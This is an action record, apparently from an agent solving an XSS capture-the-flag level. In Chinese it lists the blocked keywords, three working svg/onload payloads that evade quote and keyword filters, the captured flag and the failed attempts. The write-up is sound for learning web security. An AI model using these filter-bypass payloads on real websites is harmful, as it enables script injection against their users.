# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: Flag已获取，记录证据后收口子任务

## Params

```json
{"@action":"output_evidence","evidence":"## XSS Level 13 成功绕过与Flag提取\n\n### 过滤规则确认\n- `script` 关键字拦截\n- `onerror` 关键字拦截\n- `'` (单引号) 字符拦截\n- 空格在某些组合中被拦截（如 `onfocus=alert(\"XSS\") autofocus`）\n\n### 成功Payload\n1. `\u003csvg/onload=alert(\"XSS\")\u003e` — 用双引号替代单引号，用onload替代onerror，用svg替代img/script\n2. `\u003csvg/onload=alert(/XSS/.source)\u003e` — 用正则对象.source属性避免任何引号\n3. `\u003csvg/onload=alert(String.fromCharCode(88,83,83))\u003e` — 用字符编码完全避免引号\n\n### Flag\n`flag{0f8d7152-07c4-4be5-a744-e356fafc5a8e}`\n来源：GET /page?name=\u003csvg/onload=alert(/XSS/.source)\u003e 响应体中 `.solution-text` div 内，显示 \"Congratulations! Here is the flag:\"\n\n### 失败Payload对照\n- `alert(\"XSS\")` 纯JS无HTML标签 → TypeError（服务端未识别为有效XSS触发）\n- `alert(` + 反引号 + `XSS` + 反引号 + `)` → 同上TypeError\n- `\u003cimg src=x onfocus=alert(\"XSS\") autofocus\u003e` → 被拦截 `' '`,  空格字符在事件属性闭合后触发过滤","human_readable_thought":"Flag已获取，记录证据后收口子任务","identifier":"flag_obtained_xss13"}
```

